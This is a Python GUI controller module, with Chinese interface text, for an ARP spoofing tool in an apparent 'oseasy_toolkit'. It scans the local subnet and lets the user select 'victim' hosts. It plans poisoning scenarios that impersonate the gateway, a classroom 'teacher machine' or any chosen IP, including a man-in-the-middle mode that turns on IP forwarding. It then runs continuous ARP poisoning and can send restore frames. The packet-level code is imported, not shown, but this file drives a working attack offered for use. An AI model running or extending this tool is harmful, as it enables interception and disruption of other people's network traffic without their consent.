# -*- coding: utf-8 -*-
"""ARP 工具（xenthon Fluent 版）：场景计划、扫描、投毒、恢复。"""
from __future__ import annotations

import ipaddress
import threading
from dataclasses import dataclass, replace

from oseasy_toolkit.domain import arp_plan as PLAN
from oseasy_toolkit.features.discovery import arp as ARP

from .. import xent
from ..xent import get as get_xt
from .common import append_log, log_view

_DIRS = ()
_STOP = None
_FORWARD_OLD = None


@dataclass(frozen=True)
class ArpState:
    ifaces: tuple = ()
    iface_index: int = 0
    scenario: int = 0
    gateway_ip: str = ""
    gateway_mac: str = ""
    teacher_ip: str = ""
    teacher_mac: str = ""
    custom_ip: str = ""
    custom_mac: str = ""
    scan_rows: tuple = ()
    selected: tuple = ()
    preview: tuple = ()
    forward_planned: bool = False
    running: bool = False
    busy: bool = False
    status: str = "请刷新网卡"
    log: tuple = ()


def init_state():
    return ArpState()


def _row(state):
    if not state.ifaces:
        return None
    index = state.iface_index % len(state.ifaces)
    return state.ifaces[index]


def _scenario(state):
    index = state.scenario % len(PLAN.SCENARIOS)
    return PLAN.SCENARIOS[index]


def _restore_forward():
    global _FORWARD_OLD
    old = _FORWARD_OLD
    _FORWARD_OLD = None
    if old is None:
        return
    try:
        ARP.forward_set(bool(old))
    except Exception:          # noqa: BLE001
        pass


def handle(state, msg, rt, auth=False):
    global _DIRS, _STOP, _FORWARD_OLD
    action = msg[1] if len(msg) > 1 else ""
    if action in ("gateway_ip", "gateway_mac", "teacher_ip", "teacher_mac",
                  "custom_ip", "custom_mac"):
        return replace(state, **{action: str(msg[2])})
    if action == "refresh":
        if state.busy:
            return state

        def work():
            try:
                rows = ARP.ifaces(refresh=True)
            except Exception as exc:          # noqa: BLE001
                xent.post(("arp", "refresh_error", str(exc)))
                return
            data = tuple((str(r.get("name") or ""), str(r.get("mac") or ""),
                          str(r.get("ip") or ""), int(r.get("prefix") or 24),
                          str(r.get("gateway") or ""), str(r.get("device") or ""),
                          bool(r.get("up"))) for r in rows)
            xent.post(("arp", "ifaces", data))

        rt.spawn(work, "arp-ifaces")
        return replace(state, busy=True, status="正在刷新网卡…")
    if action == "ifaces":
        rows = tuple(msg[2] or ())
        index = 0
        for i, row in enumerate(rows):
            if row[6] and row[4]:
                index = i
                break
        else:
            for i, row in enumerate(rows):
                if row[6] or row[2]:
                    index = i
                    break
        gateway = rows[index][4] if rows else ""
        return replace(state, ifaces=rows, iface_index=index, gateway_ip=gateway,
                       busy=False, scan_rows=(), selected=(), preview=(),
                       status=("已刷新 %d 块网卡" % len(rows)) if rows else "没有可用网卡",
                       log=append_log(state.log, "网卡已刷新：%d 块" % len(rows)))
    if action == "refresh_error":
        return replace(state, busy=False, status="刷新网卡失败",
                       log=append_log(state.log, "刷新网卡失败：%s" % msg[2]))
    if action == "iface":
        index = int(msg[2]) % max(1, len(state.ifaces))
        row = state.ifaces[index] if state.ifaces else None
        return replace(state, iface_index=index, preview=(),
                       gateway_ip=(row[4] if row else state.gateway_ip))
    if action == "scenario":
        return replace(state, scenario=int(msg[2]) % len(PLAN.SCENARIOS),
                       preview=())
    if action == "toggle_victim":
        ip, checked = str(msg[2]), bool(msg[3])
        selected = list(state.selected)
        if checked and ip not in selected:
            selected.append(ip)
        if not checked and ip in selected:
            selected.remove(ip)
        return replace(state, selected=tuple(selected))
    if action == "scan":
        if state.busy:
            return state
        row = _row(state)
        if row is None:
            return replace(state, log=append_log(state.log, "请先刷新网卡"))
        name, ip, prefix = row[0], row[2], row[3] or 24
        if not ip:
            return replace(state, log=append_log(state.log, "网卡没有 IPv4 地址"))
        try:
            cidr = str(ipaddress.ip_interface("%s/%s" % (ip, prefix)).network)
        except Exception as exc:          # noqa: BLE001
            return replace(state, log=append_log(state.log, "网段无效：%s" % exc))

        def work():
            try:
                rows = ARP.scan_cidr(cidr, iface=name, timeout=1.6)
            except Exception as exc:          # noqa: BLE001
                xent.post(("arp", "scan_error", str(exc)))
                return
            data = tuple((str(r.get("ip") or ""), str(r.get("mac") or ""))
                         for r in rows)
            xent.post(("arp", "scan_done", data, cidr))

        rt.spawn(work, "arp-scan")
        return replace(state, busy=True, status="正在扫描 %s …" % cidr,
                       preview=(),
                       log=append_log(state.log, "扫描网段 %s …" % cidr))
    if action == "scan_done":
        rows = tuple(msg[2] or ())
        selected = tuple(ip for ip, _mac in rows)
        return replace(state, scan_rows=rows, selected=selected, busy=False,
                       status="扫描完成：%d 台" % len(rows),
                       log=append_log(state.log, "扫描 %s 完成：发现 %d 台设备" % (msg[3], len(rows))))
    if action == "scan_error":
        return replace(state, busy=False, status="扫描失败",
                       log=append_log(state.log, "扫描失败：%s" % msg[2]))
    if action == "plan":
        if state.busy:
            return state
        row = _row(state)
        if row is None:
            return replace(state, log=append_log(state.log, "请先刷新网卡"))
        name, my_mac, my_ip, prefix, _gw, device, _up = row
        key = _scenario(state).key
        macs = dict((ip, mac) for ip, mac in state.scan_rows)
        selected = list(state.selected)
        gw_ip, gw_mac = state.gateway_ip.strip(), state.gateway_mac.strip()
        teacher_ip, teacher_mac = state.teacher_ip.strip(), state.teacher_mac.strip()
        custom_ip, custom_mac = state.custom_ip.strip(), state.custom_mac.strip()

        def work():
            ctx = {
                "my_mac": my_mac, "my_ip": my_ip,
                "local_ips": [r[2] for r in state.ifaces if r[2]],
                "prefix": prefix,
                "gateway_ip": gw_ip, "gateway_mac": gw_mac,
                "teacher_ip": teacher_ip, "teacher_mac": teacher_mac,
                "custom_ip": custom_ip, "custom_mac": custom_mac,
                "victims": [{"ip": ip, "mac": macs.get(ip, "")} for ip in selected],
                "forward_ok": ARP.forward_supported()[0],
                "neighbors": [{"ip": ip, "mac": mac} for ip, mac in state.scan_rows],
            }
            for label, ip_key, mac_key in (("网关", "gateway_ip", "gateway_mac"),
                                           ("教师机", "teacher_ip", "teacher_mac"),
                                           ("自定 IP", "custom_ip", "custom_mac")):
                ip = ctx[ip_key]
                if ip and not ctx[mac_key]:
                    try:
                        mac = ARP.resolve_mac(ip, iface=name, timeout=1.2)
                    except Exception:          # noqa: BLE001
                        mac = ""
                    if mac:
                        ctx[mac_key] = mac
                        xent.post(("arp", "log", "%s %s 的 MAC 解析为 %s" % (label, ip, mac)))
            if key in ("gateway", "both", "mitm") and not ctx["gateway_mac"]:
                try:
                    mac = ARP.resolve_mac(ctx["gateway_ip"], iface=name, timeout=1.2)
                except Exception:          # noqa: BLE001
                    mac = ""
                if mac:
                    ctx["gateway_mac"] = mac
                    xent.post(("arp", "log", "网关 %s 的 MAC 解析为 %s" % (ctx["gateway_ip"], mac)))
            out = PLAN.build(key, ctx)
            lines = []
            for line in out.get("problems") or []:
                lines.append("[问题] " + str(line))
            for line in out.get("warnings") or []:
                lines.append("[提示] " + str(line))
            for line in out.get("steps") or []:
                lines.append("[步骤] " + str(line))
            if out.get("summary"):
                lines.append("[概要] " + str(out["summary"]))
            if out.get("restore_hint"):
                lines.append("[恢复] " + str(out["restore_hint"]))
            globals()["_DIRS"] = tuple(out.get("dirs") or [])
            xent.post(("arp", "macs", ctx["gateway_mac"], ctx["teacher_mac"],
                       ctx["custom_mac"]))
            xent.post(("arp", "plan_done", bool(out.get("ok")), tuple(lines),
                       bool(out.get("forward")), len(out.get("dirs") or [])))

        rt.spawn(work, "arp-plan")
        return replace(state, busy=True, status="正在生成计划…", preview=())
    if action == "macs":
        return replace(state, gateway_mac=msg[2], teacher_mac=msg[3], custom_mac=msg[4])
    if action == "plan_done":
        ok, lines, forward, count = bool(msg[2]), tuple(msg[3] or ()), bool(msg[4]), int(msg[5])
        status = ("计划可执行：%d 个方向" % count) if ok else "计划未就绪"
        return replace(state, busy=False, preview=lines, forward_planned=forward,
                       status=status, log=append_log(state.log, status))
    if action == "poison":
        if state.running:
            return replace(state, log=append_log(state.log, "投毒已在运行"))
        if not _DIRS:
            return replace(state, log=append_log(state.log, "请先预览计划并确保可执行"))
        row = _row(state)
        if row is None:
            return replace(state, log=append_log(state.log, "请先刷新网卡"))
        device, my_mac = row[5], row[1]
        if not device or not my_mac:
            return replace(state, log=append_log(state.log, "网卡缺少 MAC 或设备名"))
        evt = threading.Event()
        _STOP = evt
        log = state.log
        if state.forward_planned:
            try:
                old = ARP.forward_get()
                ok, note = ARP.forward_set(True)
                if ok:
                    _FORWARD_OLD = old
                    log = append_log(log, note)
                else:
                    log = append_log(log, "转发未打开：%s" % note)
            except Exception as exc:          # noqa: BLE001
                log = append_log(log, "转发设置失败：%s" % exc)

        def work():
            def on_tick(rounds, sent):
                xent.post(("arp", "tick", rounds, sent))
            try:
                sent = ARP.poison(list(_DIRS), device, my_mac, interval=2.0,
                                  count=0, stop_event=evt, on_tick=on_tick)
            except Exception as exc:          # noqa: BLE001
                xent.post(("arp", "poison_error", str(exc)))
            else:
                xent.post(("arp", "poison_done", sent))

        rt.spawn(work, "arp-poison")
        return replace(state, running=True, status="投毒中…", log=log)
    if action == "tick":
        return replace(state, status="投毒中… 第 %d 轮 / 已发 %d 帧" % (int(msg[2]), int(msg[3])),
                       log=append_log(state.log, "投毒第 %d 轮，累计 %d 帧" % (int(msg[2]), int(msg[3]))))
    if action == "stop":
        if _STOP is not None:
            _STOP.set()
        return replace(state, status="正在停止投毒…",
                       log=append_log(state.log, "已请求停止投毒"))
    if action == "poison_done":
        _STOP = None
        _restore_forward()
        return replace(state, running=False, status="已停止投毒",
                       log=append_log(state.log, "投毒结束：共发送 %s 帧" % msg[2]))
    if action == "poison_error":
        _STOP = None
        _restore_forward()
        return replace(state, running=False, status="投毒失败",
                       log=append_log(state.log, "投毒失败：%s" % msg[2]))
    if action == "restore":
        if state.running or state.busy:
            return replace(state, log=append_log(state.log, "请先停止投毒再恢复"))
        if not _DIRS:
            return replace(state, log=append_log(state.log, "没有可恢复的方向（先执行计划）"))
        row = _row(state)
        if row is None:
            return replace(state, log=append_log(state.log, "请先刷新网卡"))
        device = row[5]

        def work():
            try:
                done, skipped = ARP.restore(
                    list(_DIRS), device, repeat=3,
                    on_log=lambda text, tag="info": xent.post(("arp", "log", str(text))))
            except Exception as exc:          # noqa: BLE001
                xent.post(("arp", "restore_done", 0, [str(exc)]))
                return
            xent.post(("arp", "restore_done", int(done), list(skipped or [])))

        rt.spawn(work, "arp-restore")
        return replace(state, busy=True, status="正在恢复 ARP…",
                       log=append_log(state.log, "正在发送恢复帧…"))
    if action == "restore_done":
        done, skipped = int(msg[2] or 0), list(msg[3] or [])
        log = append_log(state.log, "恢复完成：%d 个方向" % done)
        if skipped:
            log = append_log(log, "缺真实 MAC 无法恢复：%s" % "、".join(map(str, skipped)))
        return replace(state, busy=False, status="恢复完成", log=log)
    if action == "log":
        return replace(state, log=append_log(state.log, msg[2]))
    return state


def view(state):
    xt = get_xt()
    def row(label, widget):
        return xt.row(xt.text(label, fontsize=12, w=96), widget,
                      gap=8, items="center", fill=True)
    iface_labels = [("%s  %s  (%s)" % (r[0], r[2] or "无 IP", r[1] or "无 MAC"))
                    for r in state.ifaces] or ["（请先刷新网卡）"]
    scenario_labels = ["%d. %s" % (i + 1, s.label) for i, s in enumerate(PLAN.SCENARIOS)]
    one = _scenario(state)
    iface_card = xt.card(
        xt.text("网卡与场景", fontsize=15, fontweight="semi_bold"),
        row("网卡", xt.combo(items=iface_labels, sel=state.iface_index, w=380,
                           on_select=lambda i: ("arp", "iface", i))),
        row("场景", xt.combo(items=scenario_labels, sel=state.scenario, w=380,
                           on_select=lambda i: ("arp", "scenario", i))),
        xt.text(one.one_line + " · 危险度：" + PLAN.DANGER_TEXT.get(one.danger, "?"),
                fontsize=12, textwrap=True),
        xt.row(
            xt.button("刷新网卡", style="accent" if not state.ifaces else "standard",
                      enabled=not state.busy,
                      on_invoke=("arp", "refresh")),
            xt.button("扫描网段", enabled=bool(state.ifaces) and not state.busy,
                      on_invoke=("arp", "scan")),
            gap=8, items="center", wrap="wrap",
        ),
        gap=8, items="stretch",
    )
    target_card = xt.card(
        xt.text("目标与真实 MAC", fontsize=15, fontweight="semi_bold"),
        row("网关 IP", xt.textbox("如 192.168.1.1", text=state.gateway_ip,
                                on_change=lambda t: ("arp", "gateway_ip", t))),
        row("网关 MAC", xt.textbox("留空自动解析", text=state.gateway_mac,
                                 on_change=lambda t: ("arp", "gateway_mac", t))),
        row("教师机 IP", xt.textbox("场景需要时填写", text=state.teacher_ip,
                                  on_change=lambda t: ("arp", "teacher_ip", t))),
        row("教师机 MAC", xt.textbox("留空自动解析", text=state.teacher_mac,
                                   on_change=lambda t: ("arp", "teacher_mac", t))),
        row("自定 IP", xt.textbox("冒充任意 IP 时填写", text=state.custom_ip,
                                on_change=lambda t: ("arp", "custom_ip", t))),
        row("自定 MAC", xt.textbox("留空自动解析", text=state.custom_mac,
                                 on_change=lambda t: ("arp", "custom_mac", t))),
        gap=8, items="stretch",
    )
    rows = list(state.scan_rows[:60])
    if rows:
        boxes = [xt.checkbox("%s   %s" % (ip, mac), checked=ip in state.selected,
                             on_change=lambda v, ip=ip: ("arp", "toggle_victim", ip, v))
                 for ip, mac in rows]
        victim_body = xt.scroll(xt.column(*boxes, gap=2, items="stretch"),
                                h=130, grow=1, fill=True, items="stretch",
                                vbar="auto")
    else:
        victim_body = xt.text("扫描网段后在此勾选受害机。", fontsize=12)
    victim_card = xt.card(
        xt.text("受害机（已选 %d）" % len(state.selected), fontsize=15,
                fontweight="semi_bold"),
        victim_body,
        gap=6, items="stretch",
    )
    action_card = xt.card(
        xt.row(
            xt.button("预览计划", style="accent", enabled=not state.busy and not state.running,
                      on_invoke=("arp", "plan")),
            xt.button("开始投毒", style="accent", enabled=not state.running and not state.busy,
                      on_invoke=("arp", "poison")),
            xt.button("停止", enabled=state.running,
                      on_invoke=("arp", "stop")),
            xt.button("恢复 ARP", enabled=not state.running and not state.busy,
                      on_invoke=("arp", "restore")),
            xt.progressring(w=18, h=18) if state.busy or state.running else None,
            xt.text(state.status, fontsize=12),
            gap=8, items="center", wrap="wrap",
        ),
        gap=6, items="stretch",
    )
    preview_lines = list(state.preview) or ["（尚未生成计划）"]
    preview_card = xt.card(
        xt.text("计划预览", fontsize=15, fontweight="semi_bold"),
        xt.scroll(
            xt.column(*[xt.text(line, fontsize=11, selectable=True, textwrap=True)
                         for line in preview_lines],
                      gap=2, items="stretch"),
            h=150, grow=1, fill=True, items="stretch", hbar="auto",
        ),
        gap=6, items="stretch",
    )
    return xt.column(
        xt.text("ARP 工具", fontsize=24, fontweight="semi_bold"),
        xt.text("同网段 ARP 计划、投毒与恢复（xenthon Fluent 版）。", fontsize=12),
        xt.row(
            xt.column(iface_card, target_card, victim_card, gap=10, items="stretch", w=520),
            xt.column(action_card, preview_card,
                      log_view(state.log, height=200, key="arp-log"),
                      gap=10, items="stretch", grow=1, fill=True),
            gap=12, items="stretch", grow=1, fill=True,
        ),
        gap=10, items="stretch", grow=1, p=20,
    )


def shutdown():
    global _STOP
    if _STOP is not None:
        try:
            _STOP.set()
        except Exception:          # noqa: BLE001
            pass
        _STOP = None
    _restore_forward()


__all__ = ["ArpState", "init_state", "handle", "view", "shutdown"]
